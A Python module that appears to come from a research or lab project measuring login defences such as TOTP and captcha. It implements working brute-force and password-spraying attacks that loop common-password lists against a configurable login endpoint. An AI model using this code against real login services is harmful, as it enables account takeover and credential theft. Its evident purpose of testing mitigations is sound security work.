import time
from datetime import datetime
import requests
from config import *
from loguru import logger
from login import Login
from tqdm import tqdm
import os


class Attacker:
    """
    Simulates an attacker trying to crack as much passwords.
    The class offers 2 attack types - password spraying and brute-forcing
    The class supports 3 types of logins - normal, totp and captcha
    """
    DEFAULT_MAX_ATTEMPTS = 50000
    TIMEOUT = 7200  # 2 hours in seconds 
    SLEEP_BETWEEN_ATTEMPTS = 0.0009  # needed so server doesn't disconnect from too high amount of requests

    def __init__(self, mitigations=MITIGATIONS, max_attempts=DEFAULT_MAX_ATTEMPTS, timeout=TIMEOUT,
                 login_endpoint=LOGIN_ENDPOINT):
        self.mitigations = mitigations
        self.max_attempts = max_attempts
        self.timeout = timeout
        self.login_endpoint = login_endpoint
        self.attempts = 0
        self.start_time = datetime.now()

    def attack(self, users_file, passwords_file, attack_type):
        """
        Commence an attack using the users from 'users_file' and the password dictionary 'passwords_file'
        :param users_file: file with list of users to crack
        :param passwords_file: passowrd dictionary to use
        :param attack_type: BRUTE_FORCE or PASSWORD_SPRAY
        """
        if attack_type == BRUTE_FORCE:
            return self.bf_attack(users_file, passwords_file)

        elif attack_type == PASSWORD_SPRAY:
            return self.spray_attack(users_file, passwords_file)

        raise NotImplementedError()

    def bf_user(self, username, password_list):
        """
        Initiates a bf attack against given username
        :param username: username to attack
        :param password_list: password dict to use
        :return: result of attack
        """
        result = False
        for password in password_list:
            self.check_limits()

            result = Login.attempt_login(username, password, self.login_endpoint, self.mitigations)
            time.sleep(self.SLEEP_BETWEEN_ATTEMPTS)

            if result:
                logger.success(f"Brute Forced {username} with password {password}")
                break

        return result

    def spray_password(self, password, user_list):
        """
        Initiates a password spray attack against given username
        :param username: username to attack
        :param password_list: password dict to use
        :return: result of attack
        """
        result = False
        for username in user_list:
            self.check_limits()

            result = Login.attempt_login(username, password, self.login_endpoint, self.mitigations)
            time.sleep(self.SLEEP_BETWEEN_ATTEMPTS)

            if result:
                logger.success(f"Sprayed {password} on user {username}!")
                break

        return result

    def bf_attack(self, users_file, passwords_file):
        """
        Initiates a bf attack against given usernames
        :param username: username to attack
        :param password_list: password dict to use
        :return: result of attack
        """
        users = self.read_users(users_file)
        passwords = self.read_passwords(passwords_file)

        logger.info(f"Attempting to Brute-Force {len(users)} users with {len(passwords)} passwords")
        for user in tqdm(users):
            self.bf_user(user, passwords)

    def spray_attack(self, users_file, passwords_file):
        """
        Initiates a password spraying attack against given usernames
        :param username: username to attack
        :param password_list: password dict to use
        :return: result of attack
        """
        users = self.read_users(users_file)
        passwords = self.read_passwords(passwords_file)

        logger.info(f"Attempting to Spray {len(passwords)} Passwords with {len(users)} users")
        for password in tqdm(passwords):
            self.spray_password(password, users)

    def read_users(self, users_file):
        with open(users_file, "r") as f:
            users = f.read().split('\n')

        logger.info(f"Read {len(users)} users from {users_file}")
        return users

    def read_passwords(self, passwords_file):
        with open(passwords_file, "r") as f:
            passwords = f.read().split('\n')

        logger.info(f"Read {len(passwords)} passwords from {passwords_file}")
        return passwords

    def send_save_results_command(self):
        requests.post(SAVE_RESULTS_ENDPOINT, timeout=10)

    def check_limits(self):
        self.attempts += 1
        if self.attempts >= self.max_attempts:
            logger.critical("Too many attempts. Giving up.")
            self.send_save_results_command()  # Ensure server saves results before exiting
            exit(1)
        if (datetime.now() - self.start_time).total_seconds() > self.timeout:
            logger.critical("Passed time limit")
            self.send_save_results_command()  # Ensure server saves results before exiting
            exit(2)

if __name__ == "__main__":

    PROJECT_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    users_file_path = os.path.join(PROJECT_ROOT, "data_files", "users")
    passwords_file_path = os.path.join(PROJECT_ROOT, "data_files", "top_100_password")

    if ATTACK_TYPE == BRUTE_FORCE:
        passwords_file_path = os.path.join(PROJECT_ROOT, "data_files", "top_10k_password")
    else:
        passwords_file_path = os.path.join(PROJECT_ROOT, "data_files", "top_100_password")

    # create attacker module
    attacker = Attacker()

    # run attack
    attacker.attack(users_file_path, passwords_file_path, ATTACK_TYPE)

    # send stop command so server can review results
    attacker.send_save_results_command()